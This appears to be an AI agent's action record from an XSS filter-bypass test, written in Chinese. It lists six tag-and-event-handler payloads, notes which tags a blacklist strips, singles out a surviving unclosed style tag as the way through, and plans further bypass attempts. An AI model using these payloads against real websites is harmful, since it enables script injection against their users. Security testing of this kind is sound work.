# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 子任务 1-5 高级绕过测试结果\n\n### 已测试 6 组 payload（对应任务要求的 6 个方向）\n\n| # | Payload | 结果 | 判定 |\n|---|---------|------|------|\n| 1 | `\u003cdetails open ontoggle=alert('XSS')\u003e` | 完全移除 | details 在黑名单 |\n| 2 | `\u003cmarquee onstart=alert('XSS')\u003eXSS\u003c/marquee\u003e` | 标签移除，文本XSS保留 | marquee 在黑名单 |\n| 3 | `\u003cselect autofocus onfocus=alert('XSS')\u003e` | 完全移除 | select 在黑名单 |\n| 4 | `\u003cstyle\u003e@keyframes x{from{color:red}to{color:blue}}\u003c/style\u003e\u003cdiv style=\"animation-name:x\" onanimationstart=\"alert('XSS')\"\u003e\u003c/div\u003e` | `\u003cstyle\u003e` 开标签存活，`\u003c/style\u003e` 和 `\u003cdiv\u003e`/`\u003c/div\u003e` 被移除 | **style 开标签不在黑名单** |\n| 5 | `\u003ciframe src=javascript:alert('XSS')\u003e\u003c/iframe\u003e` | 完全移除 | iframe 在黑名单 |\n| 6 | `\u003cxss onfocus=alert('XSS') autofocus tabindex=1\u003eXSS\u003c/xss\u003e` | 标签移除，文本XSS保留 | xss 在黑名单 |\n\n### 关键发现\n\n1. **`\u003cstyle\u003e` 开标签未被过滤**：`\u003cstyle\u003e@keyframes x{from{color:red}to{color:blue}}` 完整保留在响应体中。`\u003c/style\u003e` 被移除。这是绕过的关键突破口。\n2. **黑名单极广**：script, img, svg, a, input, details, select, marquee, iframe, xss, div 均在黑名单中。\n3. **过滤模式**：黑名单标签的开闭标签均被移除；容器标签内文本保留，void元素整体消失。\n\n### 下一步方向（供子任务 1-6 浏览器验证）\n\n- `\u003cstyle\u003e` 存活意味着可尝试 CSS-based XSS：利用 `@import` 或 `expression()`（需IE）\n- 更关键：`\u003cstyle\u003e` 开标签存活 + `\u003c/style\u003e` 被移除 → 浏览器将后续内容吞入 style 块（CSS 上下文），可能改变解析行为\n- 需测试非黑名单标签：`textarea`、`object`、`embed`、`video`、`audio`、`body`、`form`、`p`、`b`、`span` 等","identifier":"style_tag_survival_finding","next_movements":[{"id":"adv_bypass_6_groups","op":"done"}],"server_name":""}
```

